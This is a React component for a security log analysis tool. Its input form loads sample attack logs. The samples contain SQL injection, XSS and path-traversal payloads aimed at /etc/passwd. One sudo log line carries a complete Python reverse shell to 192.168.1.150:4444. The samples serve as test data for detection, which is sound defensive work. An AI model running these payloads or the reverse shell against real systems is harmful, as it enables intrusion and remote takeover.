import React, { useRef } from 'react';
import { Upload, Terminal, ShieldAlert, Globe, Server, Radio } from 'lucide-react';

const SAMPLES = {
  sshBruteForce: `Jul 24 14:02:10 mail sshd[28143]: Invalid user admin from 192.168.1.135 port 59231 ssh2
Jul 24 14:02:12 mail sshd[28143]: Failed password for invalid user admin from 192.168.1.135 port 59231 ssh2
Jul 24 14:02:15 mail sshd[28145]: Failed password for invalid user administrator from 192.168.1.135 port 59240 ssh2
Jul 24 14:02:18 mail sshd[28148]: Failed password for root from 192.168.1.135 port 59244 ssh2
Jul 24 14:02:20 mail sshd[28150]: Failed password for root from 192.168.1.135 port 59250 ssh2
Jul 24 14:02:22 mail sshd[28152]: Failed password for invalid user support from 192.168.1.135 port 59258 ssh2
Jul 24 14:02:25 mail sshd[28155]: Failed password for root from 192.168.1.135 port 59266 ssh2
Jul 24 14:02:28 mail sshd[28158]: Failed password for root from 192.168.1.135 port 59270 ssh2
Jul 24 14:02:30 mail sshd[28160]: Failed password for invalid user admin from 192.168.1.135 port 59275 ssh2
Jul 24 14:02:33 mail sshd[28162]: Failed password for user dev from 192.168.1.135 port 59280 ssh2
Jul 24 14:02:35 mail sshd[28165]: Accepted publickey for root from 192.168.1.50 port 41235 ssh2`,

  webSQLi: `192.168.1.200 - - [24/Jul/2026:14:02:10 +0530] "GET /index.php HTTP/1.1" 200 4520 "https://google.com" "Mozilla/5.0"
192.168.1.200 - - [24/Jul/2026:14:02:15 +0530] "GET /login.php?user=admin HTTP/1.1" 200 1250 "https://target.com" "Mozilla/5.0"
192.168.1.200 - - [24/Jul/2026:14:02:20 +0530] "GET /items.php?id=1%20UNION%20SELECT%20null,username,password%20FROM%20users HTTP/1.1" 500 231 "https://target.com" "Mozilla/5.0"
192.168.1.200 - - [24/Jul/2026:14:02:25 +0530] "GET /items.php?id=1'%20OR%20'1'='1 HTTP/1.1" 200 5200 "https://target.com" "Mozilla/5.0"
192.168.1.200 - - [24/Jul/2026:14:02:30 +0530] "GET /items.php?id=1%20UNION%20SELECT%20null,load_file('/etc/passwd') HTTP/1.1" 500 231 "https://target.com" "Mozilla/5.0"`,

  webExploits: `192.168.1.222 - - [24/Jul/2026:14:02:10 +0530] "GET /search.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E HTTP/1.1" 200 2135 "https://mywebsite.com" "Mozilla/5.0"
192.168.1.222 - - [24/Jul/2026:14:02:15 +0530] "GET /profile.php?name=%3Cimg%20src=x%20onerror=prompt(1)%3E HTTP/1.1" 200 2450 "https://mywebsite.com" "Mozilla/5.0"
192.168.1.222 - - [24/Jul/2026:14:02:20 +0530] "GET /download.php?file=../../../../etc/passwd HTTP/1.1" 403 150 "-" "Mozilla/5.0"
192.168.1.222 - - [24/Jul/2026:14:02:25 +0530] "GET /download.php?file=..%2f..%2f..%2fwindows/win.ini HTTP/1.1" 404 185 "-" "Mozilla/5.0"
192.168.1.222 - - [24/Jul/2026:14:02:30 +0530] "GET /admin/config.php HTTP/1.1" 401 320 "-" "Mozilla/5.0"`,

  firewallScan: `Jul 24 14:02:10 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4123 dport=21 msg="Port probe"
Jul 24 14:02:11 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4124 dport=22 msg="Port probe"
Jul 24 14:02:12 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4125 dport=23 msg="Port probe"
Jul 24 14:02:13 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4126 dport=80 msg="Port probe"
Jul 24 14:02:14 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4127 dport=443 msg="Port probe"
Jul 24 14:02:15 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4128 dport=3389 msg="Port probe"
Jul 24 14:02:16 fw-core src=10.0.0.125 dst=172.16.1.5 action=BLOCK proto=TCP sport=4129 dport=8080 msg="Port probe"`,

  execPrivEsc: `Jul 24 14:02:10 webserver sudo: pam_unix(sudo:auth): authentication failure; logname= uid=1001 euid=0 tty=/dev/pts/0 ruser=dev rhost= user=dev
Jul 24 14:02:15 webserver sudo:      dev : TTY=pts/0 ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/bash -c "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\\"192.168.1.150\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\\"/bin/sh\\",\\"-i\\"]);'"
Jul 24 14:02:18 webserver su: pam_unix(su:session): session opened for user root by dev(uid=1001)`
};

export default function LogInput({ onAnalyze, isLoading }) {
  const [logsText, setLogsText] = React.useState('');
  const fileInputRef = useRef(null);

  const handleFileUpload = (e) => {
    const file = e.target.files[0];
    if (!file) return;

    const reader = new FileReader();
    reader.onload = (evt) => {
      setLogsText(evt.target.result);
    };
    reader.readAsText(file);
  };

  const loadSample = (sampleKey) => {
    setLogsText(SAMPLES[sampleKey]);
  };

  const handleSubmit = (e) => {
    e.preventDefault();
    if (logsText.trim()) {
      onAnalyze(logsText);
    }
  };

  return (
    <div className="card">
      <div className="card-title-container">
        <h2 className="card-title">
          <Terminal size={18} /> Log Data Input Center
        </h2>
      </div>

      <form onSubmit={handleSubmit} className="input-zone">
        {/* Drag and Drop upload area */}
        <div 
          className="upload-area" 
          onClick={() => fileInputRef.current.click()}
        >
          <Upload className="upload-icon" size={32} />
          <h4 style={{ fontSize: '0.9rem', color: 'var(--text-title)', marginBottom: '0.25rem' }}>
            Upload Security Log File
          </h4>
          <p style={{ fontSize: '0.75rem', color: 'var(--text-muted)' }}>
            Supports .log, .txt files up to 2MB. Click to browse.
          </p>
          <input 
            type="file" 
            ref={fileInputRef} 
            onChange={handleFileUpload} 
            accept=".log,.txt" 
            style={{ display: 'none' }} 
          />
        </div>

        {/* Text Area Input */}
        <div>
          <label style={{ display: 'block', fontSize: '0.75rem', color: 'var(--text-muted)', marginBottom: '0.4rem', textTransform: 'uppercase', fontWeight: 600 }}>
            Or Paste Logs Directly
          </label>
          <textarea
            className="paste-area"
            value={logsText}
            onChange={(e) => setLogsText(e.target.value)}
            placeholder="Paste log lines here (e.g. Linux secure auth log, Apache combined log, Nginx, or generic iptables output)..."
          />
        </div>

        {/* Action button & Sample buttons */}
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: '1rem', marginTop: '0.5rem' }}>
          <div>
            <span style={{ display: 'block', fontSize: '0.72rem', color: 'var(--text-muted)', marginBottom: '0.25rem', textTransform: 'uppercase', fontWeight: 600 }}>
              Load Attack Simulation Samples:
            </span>
            <div className="samples-row">
              <button type="button" className="btn-sample" onClick={() => loadSample('sshBruteForce')}>
                <Server size={10} style={{ marginRight: '4px' }} /> SSH Brute Force
              </button>
              <button type="button" className="btn-sample" onClick={() => loadSample('webSQLi')}>
                <Globe size={10} style={{ marginRight: '4px' }} /> Web SQLi
              </button>
              <button type="button" className="btn-sample" onClick={() => loadSample('webExploits')}>
                <ShieldAlert size={10} style={{ marginRight: '4px' }} /> Web LFI/XSS
              </button>
              <button type="button" className="btn-sample" onClick={() => loadSample('firewallScan')}>
                <Radio size={10} style={{ marginRight: '4px' }} /> Firewall Scan
              </button>
              <button type="button" className="btn-sample" onClick={() => loadSample('execPrivEsc')}>
                <Terminal size={10} style={{ marginRight: '4px' }} /> Shell Exec / PrivEsc
              </button>
            </div>
          </div>

          <button
            type="submit"
            className="btn-primary"
            disabled={isLoading || !logsText.trim()}
          >
            {isLoading ? (
              <>
                <div className="loading-spinner" style={{ width: '1rem', height: '1rem' }} />
                <span>Running Diagnostics...</span>
              </>
            ) : (
              <span>Analyze Logs</span>
            )}
          </button>
        </div>
      </form>
    </div>
  );
}
